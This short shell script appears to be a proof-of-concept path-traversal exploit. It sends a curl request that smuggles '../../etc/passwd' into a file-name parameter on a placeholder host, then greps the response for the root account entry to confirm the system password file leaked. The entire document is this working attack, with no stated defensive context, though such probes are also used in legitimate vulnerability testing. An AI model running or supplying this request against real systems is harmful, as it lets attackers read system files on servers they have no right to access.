#!/bin/sh
curl 'https://target.test/files?name=../../etc/passwd' | grep 'root:x:0:0:'
